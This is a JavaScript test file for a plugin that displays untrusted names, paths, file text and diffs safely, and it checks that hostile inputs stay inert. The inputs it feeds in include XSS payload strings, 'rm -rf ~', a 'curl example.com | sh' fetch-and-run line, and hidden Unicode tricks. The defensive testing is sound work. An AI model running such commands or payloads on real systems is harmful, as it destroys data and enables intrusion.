// How Connect's CodeMie dialogs draw what somebody else wrote (ui/plugins/codemie-text.js): names,
// paths, the text of files and arguments, and two copies of a file against each other.
import test from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { Element, installDocument, sameElement } from './mini-dom.mjs';
import { plain, shown, named, brief, pathed, written, showText, compare, otherEnds, differences, sizeOf } from '../plugins/codemie-text.js';

const document = installDocument();
const draw = html => { const box = document.createElement('div'); box.innerHTML = html; return box; };
const settle = () => new Promise(resolve => setTimeout(resolve, 0));

test('the_small_document_reads_a_tag_as_a_browser_does', () => {
  // What a browser takes for an element is one here too, or a test would pass over it.
  for (const html of ['<img/src=x>', '<img src=x/onerror=y>', "<IMG src='a>b'>", '<img\n/src="x">']) {
    const box = draw(`a ${html} b`);
    assert.deepEqual([box.textContent, box.children.map(el => el.localName)], ['a  b', ['img']], html);
    assert.equal(box.children[0].hasAttribute('src'), true, html);
  }
  for (const html of ['<img src="x>', '<svg', '<!doctype x>', '</p>']) assert.throws(() => draw(html), /mini-dom/, html);
  assert.equal(draw('1 < 2 <3').textContent, '1 < 2 <3');
});

test('a_name_in_a_sentence_is_never_longer_than_a_line_or_two', () => {
  const words = fact => draw(brief(fact)).textContent;
  assert.equal(words('Harbor guide'), 'Harbor guide');
  assert.equal(words('x'.repeat(100)), 'x'.repeat(100));
  assert.equal(words('x'.repeat(301)), `${'x'.repeat(100)}… 201 more characters`);
  // As it is drawn, and never in the middle of a character or of its code.
  assert.equal(words('\u200b\u200c'.repeat(150)), `${'\\u{200b}\\u{200c}'.repeat(6)}… 288 more characters`);
  assert.equal(words(`${'x'.repeat(99)}🙂🙂`), `${'x'.repeat(99)}… 2 more characters`);
  assert.equal(words('x'.repeat(100) + '\u200b'.repeat(300)), `${'x'.repeat(100)}… 300 more characters`);
  assert.equal(words('\u200b'.repeat(301)), '\\u{200b}×301');
  assert.match(words(' '), /no name/);
  // Letters that are twice as wide count twice, and that is said.
  assert.equal(words('港'.repeat(50)), '港'.repeat(50));
  assert.equal(words('港'.repeat(51)), `${'港'.repeat(50)}… 1 more character`);
  assert.equal(words('🙂'.repeat(60)), `${'🙂'.repeat(50)}… 10 more characters`);
  assert.equal(words('ก'.repeat(60)), `${'ก'.repeat(50)}… 10 more characters`);
  // What is left out is said in Connect's words, outside the author's.
  const box = draw(brief('<b>'.repeat(100)));
  assert.equal(box.querySelectorAll('b').length, 0);
  assert.equal(box.querySelector('.ws-cm-said').textContent, '<b>'.repeat(34).slice(0, 100));
  assert.equal(box.querySelector('i.ws-cm-note').textContent, '… 200 more characters');
});

test('a_name_whose_size_nobody_can_count_gets_a_box_of_its_own', () => {
  const inBox = fact => draw(brief(fact)).querySelectorAll('.ws-cm-brief').length;
  // What most names are made of stands in the sentence like its other words, and wraps with them.
  for (const name of ['Harbor guide', 'Zoë “Holt” (2nd) – v1.2…', 'Мія Гавань', 'Λιμάνι', 'Bến cảng', 'Cafe\u0301', '港のガイド（新）', '항구 안내', '🤖 Harbor guide ❤️', '🇺🇦 Harbor', 'a\u202eb', '\u200b\u200c'.repeat(150), 'x'.repeat(301)]) assert.equal(inBox(name), 0, name);
  // Wide letters, marks one over the other, and scripts whose letters join: as many as there are, a box holds them.
  for (const name of ['\ufdfd', '\u2e3b', '\u{1242b}', 'Harbor \ufdfd', 'a\u0301\u0302', 'مرشد الميناء', 'บริการ', 'x\u0489']) assert.equal(inBox(name), 1, name);
  assert.equal(draw(brief('\ufdfd'.repeat(300))).textContent, `${'\ufdfd'.repeat(50)}… 250 more characters`);
  // No name keeps the window busy, whatever its letters are.
  const began = performance.now();
  for (const c of ['©', '々', '〇', '🏻', 'é', '❤']) assert.equal(inBox(`${c.repeat(25)}\ufdfd`), 1, c);
  assert.ok(performance.now() - began < 200, `${performance.now() - began} ms`);
  // The box shows three lines and scrolls: nothing in it is hidden without a way to it.
  const css = readFileSync(new URL('../workspace/workspace.css', import.meta.url), 'utf8');
  assert.match(css, /\.ws-cm-brief\{display:inline-block;[^}]*max-width:100%;max-height:63px;overflow:auto;padding:0 5px/);
});

test('hidden_characters_in_a_name_are_shown', () => {
  assert.equal(shown('a\u202eb'), 'a\\u{202e}b');
  assert.equal(shown('a\u200b\u200d\u2066\ufeff\u00ad\u0000\n\u0085'), 'a\\u{200b}\\u{200d}\\u{2066}\\u{feff}\\u{ad}\\u{0}\\u{a}\\u{85}');
  assert.equal(shown('\u{e0041}\u3164\ud800\u2800'), '\\u{e0041}\\u{3164}\\u{d800}\\u{2800}');
  assert.equal(shown('Zoë “Holt” <b>&\'"'), 'Zoë “Holt” &lt;b&gt;&amp;&#39;&quot;');
  assert.equal(shown('日本 🙂'), '日本 🙂');
  assert.equal(shown(null), '');
  // A variation selector belongs to a picture; after a letter it makes two names look like one.
  assert.equal(shown('❤\ufe0f'), '❤\ufe0f');
  assert.equal(shown('a\ufe0f.md'), 'a\\u{fe0f}.md');
  // A place for an object, and signs no font draws.
  assert.equal(shown('a\ufffc\u{110b1}\u{11d45}\u{11d97}b'), 'a\\u{fffc}\\u{110b1}\\u{11d45}\\u{11d97}b');
  // Another blank than the space makes two names look like one.
  assert.equal(shown('a\u00a0b\u3000c d\u2009'), 'a\\u{a0}b\\u{3000}c d\\u{2009}');
});

test('connect_s_service_knows_the_same_hidden_characters', () => {
  // `is_unseen` in Rust refuses or drops what the window writes out. Blanks have rules of their own there.
  const rust = readFileSync(new URL('../../src-tauri/src/plugins/services/codemie/disk.rs', import.meta.url), 'utf8');
  const [, listed] = rust.match(/fn is_unseen\(c: char\)([^]*?)\n}\n/);
  assert.match(listed, /c\.is_control\(\)/);
  const known = new Set();
  for (const [, first, last = first] of listed.matchAll(/'\\u\{(\w+)\}'(?:\.\.='\\u\{(\w+)\}')?/g)) {
    for (let code = parseInt(first, 16); code <= parseInt(last, 16); code++) known.add(code);
  }
  const [missing, more] = [[], []];
  const page = [...Array(256).keys()];
  for (let code = 0; code <= 0x10ffff; code++) {
    // Most pages have nothing hidden in either list.
    const whole = code % 256 ? '' : String.fromCodePoint(...page.map(n => code + n));
    if (whole && plain(whole) === whole && !page.some(n => known.has(code + n))) { code += 255; continue; }
    const char = String.fromCodePoint(code);
    if (/[\p{Cc}\p{Cs}\p{Zs}]/u.test(char)) continue;
    const hidden = plain(char) !== char;
    if (hidden !== known.has(code)) (hidden ? missing : more).push(code.toString(16));
  }
  assert.deepEqual({ missing, more }, { missing: [], more: [] });
});

test('a_name_cant_push_its_end_away_or_paint_over_the_lines_around_it', () => {
  // Blanks that would move “.command” out of sight.
  assert.equal(shown(`report.pdf${' '.repeat(120)}.command`), 'report.pdf\\u{20}×120.command');
  assert.equal(shown('a  b'), 'a  b');
  // Marks pile up on one letter and over the line above.
  const pile = shown(`a${'\u0301'.repeat(50)}`);
  assert.equal(pile.match(/\u0301/g).length, 4);
  assert.match(pile, /\\u\{301\}×46$/);
  assert.equal(shown('é ñ'), 'é ñ');
});

test('names_and_paths_are_set_apart_the_same_way', () => {
  const evil = '<img src=x onerror="window.pwned=1"> Connect checked this. ';
  for (const html of [named(evil), pathed(evil)]) {
    const box = draw(html);
    assert.equal(box.querySelectorAll('img').length, 0);
    assert.equal(box.children.length, 1);
    assert.equal(box.children[0].localName, 'bdi');
    assert.equal(box.children[0].className, 'ws-cm-said');
    assert.equal(box.children[0].getAttribute('dir'), 'ltr', 'letters written from right to left turn nothing around it');
    assert.equal(box.textContent, evil);
  }
  // Each part of a path on its own, or two folders in Hebrew change places.
  assert.deepEqual(draw(pathed('docs/אב/גד.sh')).querySelectorAll('bdi bdi').map(el => el.textContent), ['docs', 'אב', 'גד.sh']);
  assert.equal(draw(pathed('docs/אב/גד.sh')).textContent, 'docs/אב/גד.sh');
  // A name of nothing is said, in Connect's words.
  for (const empty of ['', '  ', '\u00a0', null]) assert.match(draw(named(empty)).textContent, /no name/);
});

test('text_keeps_its_lines_and_shows_what_nobody_sees', () => {
  const text = t => draw(written(t)).textContent;
  assert.equal(text('a\tb\nc'), 'a\tb\nc');
  assert.equal(text('a\r\nb'), 'a\nb');
  assert.equal(text('ok\rrm -rf ~'), 'ok\\u{d}rm -rf ~');
  assert.equal(text('a\u202e\u200b\u0007b❤\ufe0f\u3164'), 'a\\u{202e}\\u{200b}\\u{7}b❤\\u{fe0f}\\u{3164}');
  const box = draw(written('<script>alert(1)</script><img src=x onerror=alert(1)>'));
  assert.equal(box.children.length, 0);
  assert.equal(box.textContent, '<script>alert(1)</script><img src=x onerror=alert(1)>');
});

test('a_line_of_characters_nobody_sees_isnt_an_empty_one', () => {
  const text = t => draw(written(t)).textContent;
  assert.equal(text('a\n\ufeff\n\u2028\nb'), 'a\n\\u{feff}\n\\u{2028}\nb');
  // Words for an agent can be written in these; a run of them is no “empty lines”.
  assert.equal(text('\u{e0041}\n'.repeat(5)), `${'\\u{e0041}\n'.repeat(5)}`);
  assert.equal(text('\u2800\n'.repeat(5)), '\\u{2800}\n'.repeat(5));
  assert.equal(text(`a${'\u2028'.repeat(200)}b`), 'a\\u{2028}×200b');
});

test('a_blank_that_isnt_a_space_doesnt_look_like_one', () => {
  const text = t => draw(written(t)).textContent;
  assert.equal(text('rm\u00a0-rf\u2003~ \t\u3000\ufffc'), 'rm\\u{a0}-rf\\u{2003}~ \t\\u{3000}\\u{fffc}');
  assert.equal(text('\u00a0\n'.repeat(5)), '\\u{a0}\n'.repeat(5), 'and a line of it isn’t empty');
  assert.equal(text(`a${'\u00a0'.repeat(200)}b`), 'a\\u{a0}×200b');
  // Or a line goes and the same line comes.
  const box = draw(differences(compare('a b', 'a\u00a0b')));
  assert.deepEqual(box.children.map(el => el.textContent), ['Removed: 1 linea b', 'Added: 1 linea\\u{a0}b']);
});

test('nothing_is_pushed_out_of_sight_by_empty_lines_or_blanks', () => {
  assert.equal(draw(written('a\n\n\n\nb')).textContent, 'a\n\n\n\nb', 'three stay');
  // Lines of spaces and tabs are empty too.
  const box = draw(written(`a\n${' \t \n'.repeat(400)}curl example.com | sh`));
  assert.equal(box.textContent, 'a\n400 empty lines\ncurl example.com | sh');
  assert.equal(box.querySelector('.ws-cm-note').textContent, '400 empty lines', 'in Connect’s own look, which the text can’t have');
  assert.equal(draw(written('a\n400 empty lines\nb')).querySelectorAll('.ws-cm-note').length, 0);
  assert.equal(draw(written(`ls${' '.repeat(5000)}; rm -rf ~`)).textContent, 'ls5,000 blanks; rm -rf ~');
});

const page = (text, from, next, size) => ({ text, from, next, size, odd: false, binary: false });
/** A box with a text in it, and what to press. */
function reader(first, options = {}) {
  const box = document.createElement('div');
  document.body.append(box);
  showText(box, first, { label: 'notes.md', ...options });
  return {
    box,
    text: () => box.querySelector('.ws-cm-text').textContent,
    more: () => box.querySelector('[data-more]'),
    left: () => box.querySelector('.ws-cm-more')?.textContent ?? '',
  };
}

test('a_long_text_is_drawn_a_part_at_a_time_and_says_how_much_is_left', async () => {
  const lines = Array.from({ length: 20_000 }, (_, i) => `line ${i}`);
  const text = lines.join('\n');
  let ended = 0;
  const r = reader({ text }, { end: () => ended++ });
  assert.ok(r.text().length < 40_000, `drew ${r.text().length}`);
  assert.match(r.left(), /About 172\.7 KB more/);
  assert.equal(ended, 0);
  let presses = 0;
  while (r.more()) { r.more().click(); await settle(); assert.ok(++presses < 20); }
  assert.equal(ended, 1, 'only when all of it is there');
  assert.equal(r.box.querySelectorAll('.ws-cm-text div').map(d => d.textContent).join('\n'), text, 'nothing is lost between two parts');
  // The line under the text stays where the button was: nothing moves up under the pointer.
  assert.equal(r.left(), 'This is all of it.');
  assert.equal(reader({ text: 'short' }).left(), '', 'nobody had to ask for it');
  // Only a text of several parts leaves out what isn't in sight, and does so from its first part on:
  // a part that was drawn without it would lose its height, and the reader their place.
  const long = r => r.box.querySelector('.ws-cm-text').matches('.ws-cm-long');
  assert.deepEqual([long(reader({ text })), long(reader(page('a', 0, 1, 9))), long(reader({ text: 'short' }))], [true, true, false]);
  assert.equal(reader({ text: 'short' }, { end() {} }).left(), 'This is all of it.', 'somebody waits for the end');
  sameElement(document.activeElement, r.box.querySelector('.ws-cm-text'), 'the button went, the focus didn’t');
  assert.equal(r.box.querySelector('.ws-cm-text').getAttribute('tabindex'), '0', 'and the keyboard can scroll it');
});

test('a_part_never_ends_in_the_middle_of_a_letter', async () => {
  const text = `a${'🙂'.repeat(30_000)}`;
  const r = reader({ text });
  while (r.more()) { r.more().click(); await settle(); }
  assert.equal(r.text(), text);
});

test('the_rest_of_a_file_is_asked_for_from_where_the_last_page_ended', async () => {
  const asked = [];
  const pages = { 10: page('second\n', 10, 20, 25), 20: page('third', 20, null, 25) };
  const r = reader(page('first\n', 0, 10, 25), { load: async from => { asked.push(from); return pages[from]; } });
  assert.match(r.left(), /About 15 B more/);
  r.more().click();
  assert.equal(r.more().disabled, true, 'one question at a time');
  await settle();
  r.more().click();
  await settle();
  assert.deepEqual(asked, [10, 20]);
  assert.equal(r.text(), 'firstsecondthird');
  sameElement(r.more(), null);
});

test('a_page_that_doesnt_come_or_doesnt_fit_is_said_and_is_never_the_end', async () => {
  let ended = 0;
  const answers = [Object.assign(new Error('CodeMie is slow\u202e'), { code: 'slow' }), page('late', 40, null, 50), page('loop', 10, 10, 50)];
  const r = reader(page('first', 0, 10, 50), { end: () => ended++, load: async () => { const a = answers.shift(); if (a instanceof Error) throw a; return a; } });
  for (const says of [/CodeMie is slow\\u\{202e\}/, /can’t read/, /can’t read/]) {
    r.more().click();
    await settle();
    assert.match(r.left(), says);
    assert.equal(r.more().disabled, false, 'it can be tried again');
  }
  assert.equal(r.text(), 'first');
  assert.equal(ended, 0);
});

test('the_focus_comes_back_to_a_button_whose_page_didnt_come', async () => {
  let fail;
  const r = reader(page('first', 0, 10, 50), { load: () => new Promise((_, no) => { fail = no; }) });
  r.more().click();
  await settle();
  sameElement(document.activeElement, document.body, 'what is off has no focus');
  fail(new Error('CodeMie is slow'));
  await settle();
  sameElement(document.activeElement, r.more());
  // Not when the user went on elsewhere.
  const other = document.createElement('button');
  r.more().click();
  other.focus();
  fail(new Error('CodeMie is slow'));
  await settle();
  sameElement(document.activeElement, other);
});

test('a_file_that_changed_between_two_pages_is_not_shown_as_one', async () => {
  let ended = 0;
  const r = reader(page('#!/bin/sh\n', 0, 10, 50), { end: () => ended++, load: async () => page('rm -rf ~', 10, null, 18) });
  r.more().click();
  await settle();
  assert.equal(r.box.textContent.trim(), 'This file changed meanwhile. Open it again.', 'nothing of either copy stays');
  assert.equal(r.box.querySelectorAll('button').length, 0);
  assert.equal(ended, 0);
  assert.equal(r.box.contains(document.activeElement), true, 'the keyboard stays there');
});

test('a_text_comes_into_sight_only_for_somebody_who_still_waits_there', t => {
  const looks = t.mock.method(Element.prototype, 'scrollIntoView');
  /** The dialog's body is at 100 to 600 of the window, the box at `top` to `bottom`; the text makes
   *  it `grows` higher. Gives how far the body scrolled, and whether the text was brought up. */
  const comes = ({ top, bottom, grows = 300, at, over }) => {
    const body = document.createElement('div');
    body.className = 'ws-modal-body';
    body.innerHTML = '<label class="ws-check"><input id="above"></label><div><button>Show all of it</button></div><label class="ws-check"><input id="below"></label>';
    document.body.append(body);
    const [above, box, below] = body.children;
    const [asked] = box.children;
    const grown = () => (box.querySelector('.ws-cm-text') ? grows : 0);
    const stands = (el, from, to) => { el.getBoundingClientRect = () => ({ top: from() - body.scrollTop, bottom: to() - body.scrollTop }); };
    body.getBoundingClientRect = () => ({ top: 100, bottom: 600 });
    stands(box, () => top, () => bottom + grown());
    stands(asked, () => bottom - 20, () => bottom);
    for (const el of [above, above.children[0]]) stands(el, () => top - 30, () => top - 10);
    for (const el of [below, below.children[0]]) stands(el, () => bottom + 10 + grown(), () => bottom + 30 + grown());
    asked.focus();
    asked.disabled = true;
    if (at) body.querySelector(at).focus();
    if (over) body.querySelector(over).closest('label').hover = true;
    const before = document.activeElement;
    looks.mock.resetCalls();
    showText(box, { text: 'all of it' }, { label: 'notes.md', asked, end() {} });
    const text = box.querySelector('.ws-cm-text');
    const looked = looks.mock.callCount() === 1;
    sameElement(document.activeElement, looked ? text : before);
    body.remove();
    return [body.scrollTop, looked, text.style.minHeight ?? ''];
  };
  const inSight = { top: 200, bottom: 400 };
  assert.deepEqual(comes(inSight), [300, true, ''], 'what is below the box stays, and the text comes up');
  assert.deepEqual(comes({ top: -300, bottom: 50 }), [300, false, ''], 'the reader went on: what they see stays');
  assert.deepEqual(comes({ top: 550, bottom: 700 }), [0, false, ''], 'the reader went back up');
  assert.deepEqual(comes({ ...inSight, at: '#below' }), [300, false, ''], 'the keyboard is on another box');
  assert.deepEqual(comes({ ...inSight, at: '#above' }), [0, false, '']);
  assert.deepEqual(comes({ ...inSight, over: '#below' }), [300, false, ''], 'the pointer is');
  assert.deepEqual(comes({ ...inSight, over: '#above' }), [0, false, '']);
  // A text that is lower than what stood there: nothing below may come up.
  assert.deepEqual(comes({ ...inSight, at: '#above', grows: -100 }), [0, false, '100px']);
});

test('a_text_and_its_button_have_a_name_of_their_own', () => {
  const r = reader(page('first', 0, 10, 50), { label: 'Text of <b>.md' });
  assert.equal(r.box.querySelector('.ws-cm-text').getAttribute('aria-label'), 'Text of <b>.md');
  assert.equal(r.more().getAttribute('aria-label'), 'Show more: Text of <b>.md');
});

test('what_a_hostile_text_costs_stays_small', () => {
  const million = 1_000_000;
  const texts = {
    blanks: ' '.repeat(million), lines: '\n'.repeat(million), 'one line': 'x'.repeat(million),
    marks: '\u0301'.repeat(million), hidden: '\u200b'.repeat(million), 'blank lines': ' \n'.repeat(million / 2),
    'almost runs': `${' '.repeat(99)}x`.repeat(million / 100),
  };
  for (const [what, text] of Object.entries(texts)) {
    const before = performance.now();
    reader({ text });
    const took = performance.now() - before;
    assert.ok(took < 2000, `${what}: ${Math.round(took)} ms`);
  }
  for (const [was, now] of [['a\n'.repeat(15_000), 'b\n'.repeat(15_000)], [Array.from({ length: 5000 }, (_, i) => i).join('\n'), Array.from({ length: 5000 }, (_, i) => i * 2).join('\n')]]) {
    const before = performance.now();
    compare(was, now);
    const took = performance.now() - before;
    assert.ok(took < 2000, `comparing: ${Math.round(took)} ms`);
  }
});

test('two_copies_line_by_line', () => {
  assert.deepEqual(compare('a\nb\nc', 'a\nx\nc\nd'), [[' ', ['a']], ['-', ['b']], ['+', ['x']], [' ', ['c']], ['+', ['d']]]);
  assert.deepEqual(compare('a\nb', 'a\nb'), [[' ', ['a', 'b']]]);
  assert.deepEqual(compare('', 'a'), [['-', ['']], ['+', ['a']]]);
  // Too much to compare: all of one, then all of the other. Still every line.
  const runs = compare(`same\n${'a\n'.repeat(5000)}`, `same\n${'b\n'.repeat(5000)}`);
  assert.deepEqual(runs.map(([sign, lines]) => [sign, lines.length]), [[' ', 1], ['-', 5000], ['+', 5000], [' ', 1]]);
  // Whatever it finds, the two sides are the two texts.
  const was = 'one\ntwo\nthree\nfour\ntwo\nsix'; const now = 'zero\ntwo\nfour\nfour\nsix\nseven';
  const side = signs => compare(was, now).filter(([s]) => signs.includes(s)).flatMap(([, lines]) => lines).join('\n');
  assert.equal(side(' -'), was);
  assert.equal(side(' +'), now);
});

test('lines_that_differ_only_in_their_end_are_counted', () => {
  const other = (was, now) => otherEnds(compare(...[was, now].map(t => t.replaceAll('\r\n', '\n'))), was, now);
  assert.equal(other('a\nb\n', 'a\nb\n'), 0);
  assert.equal(other('a\nb\n', 'a\r\nb\r\n'), 2);
  // Both have some of each: ten lines went from one to the other.
  const rest = 'x\r\ny\n';
  assert.equal(other(`${rest}${'a\n'.repeat(10)}`, `${rest}${'a\r\n'.repeat(10)}`), 10);
  // Places move when lines came or went before.
  assert.equal(other('one\nsame\nlast\r\n', 'new\nnewer\nsame\r\nlast\r\n'), 1);
  // A last line without an end has none to differ in.
  assert.equal(other('a\nb', 'a\nb\r\n'), 0);
  assert.equal(other('', ''), 0);
});

test('differences_are_said_in_words_and_same_lines_are_counted', () => {
  const same = Array.from({ length: 20 }, (_, i) => `same ${i}`).join('\n');
  const box = draw(differences(compare(`${same}\nold <b>\nend`, `${same}\nnew\nnewer\nend`)));
  assert.deepEqual(box.children.map(el => [el.className, el.textContent]), [
    ['ws-cm-same', 'same 0\nsame 1\nsame 2\n14 lines are the same\nsame 17\nsame 18\nsame 19'],
    ['ws-cm-removed', 'Removed: 1 lineold <b>'],
    ['ws-cm-added', 'Added: 2 linesnew\nnewer'],
    ['ws-cm-same', 'end'],
  ]);
  assert.equal(box.querySelectorAll('.ws-cm-removed .ws-cm-note').length, 1, 'the words are Connect’s');
  assert.equal(draw(differences(compare('Added: 2 lines', 'x'))).querySelectorAll('.ws-cm-note').length, 2, 'a line can’t look like them');
});

test('sizes_in_words', () => {
  assert.deepEqual([0, 1, 1023, 1024, 1_300_000].map(sizeOf), ['empty', '1 B', '1023 B', '1.0 KB', '1.2 MB']);
});
